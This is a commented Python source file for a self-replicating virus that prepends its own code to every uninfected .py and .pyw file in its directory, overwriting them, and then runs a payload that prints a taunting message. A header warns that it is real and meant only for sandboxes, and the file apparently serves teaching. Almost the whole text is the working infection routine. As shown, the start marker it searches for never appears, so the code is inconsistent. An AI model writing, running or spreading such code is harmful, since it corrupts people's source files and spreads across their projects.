# ============================================================
# ⚠️⚠️⚠️  WARNING  ⚠️⚠️⚠️
# This is a REAL self-replicating virus script.
# Running it will infect EVERY .py and .pyw file in the same
# directory by prepending this file's virus section to them.
# ONLY run this inside an isolated VM or a throwaway sandbox folder.
# NEVER run it on real projects, system folders, or a Git repo.
# ============================================================

import sys      # Gives access to sys.argv (path of the currently running file)
import glob     # Lets us find files by pattern (e.g. *.py)

# ------------------------------------------------------------
# STEP 1: Read this file's own source to extract the virus section
# ------------------------------------------------------------

virusCode = []                       # Empty list that will hold the virus's own lines
currentFileName = sys.argv[0]        # Path of the currently executing script (this file)

# Open this file and read every line into a list
with open(currentFileName, 'r') as f:
    lines = f.readlines()            # readlines() returns the whole file as a list of lines

# Flag that tells us whether we are currently inside the virus section
selfReplicatingPart = False

for line in lines:
    # Start marker: when this exact line is found, enable collection
    if line == "# VIRUS SAYS HI!\n":
        selfReplicatingPart = True

    # If the flag is on, we are inside the virus section → save the line
    if selfReplicatingPart:
        virusCode.append(line)

    # End marker: after this line, stop collecting
    if line == "# VIRUS SAYS BYE!\n":
        break

# ------------------------------------------------------------
# STEP 2: Find all Python files in the current directory
# ------------------------------------------------------------

# glob.glob('*.py')  → every .py file
# glob.glob('*.pyw') → every .pyw file (windowed Python on Windows)
# The + operator concatenates the two lists
pythonFiles = glob.glob('*.py') + glob.glob('*.pyw')

# ------------------------------------------------------------
# STEP 3: For each file, check if it's already infected; if not, infect it
# ------------------------------------------------------------

for file in pythonFiles:

    # Never infect ourselves (otherwise we'd rewrite this file endlessly)
    if file == sys.argv[0]:
        continue

    # Read the victim file's content
    with open(file, 'r') as f:
        fileCode = f.readlines()

    # Infection flag: assume the victim is clean at first
    infected = False

    # Check whether the victim already contains the start marker
    for line in fileCode:
        if line == "# VIRUS SAYS HI!\n":
            infected = True
            break                    # Stop scanning once the marker is found

    # Only infect the file if it is not already infected
    if not infected:

        finalCode = []               # Final list of lines to write back to the file

        # Put the virus code at the very top of the new file
        finalCode.extend(virusCode)

        # Add one blank line to separate the virus from the original code
        finalCode.extend('\n')

        # Append the victim's original code after the virus
        finalCode.extend(fileCode)

        # Rewrite the victim file ('w' truncates the old content first)
        with open(file, 'w') as f:
            f.writelines(finalCode)

# ------------------------------------------------------------
# STEP 4: Payload — the visible effect of the virus
# ------------------------------------------------------------

def malicious_code():
    # This function only prints a message to prove the code executed.
    # In a real virus, this is where destructive actions would happen
    # (file deletion, data theft, persistence, etc.).
    print("YOU HAVE BEEN INFECTED HAHAHA !!!")

# Call the payload: this runs every time this file is executed
malicious_code()

# ⚠️ End-of-virus marker — any line after this is NOT copied into
# infected files. This must stay at the very bottom of the virus section.
# VIRUS SAYS BYE!
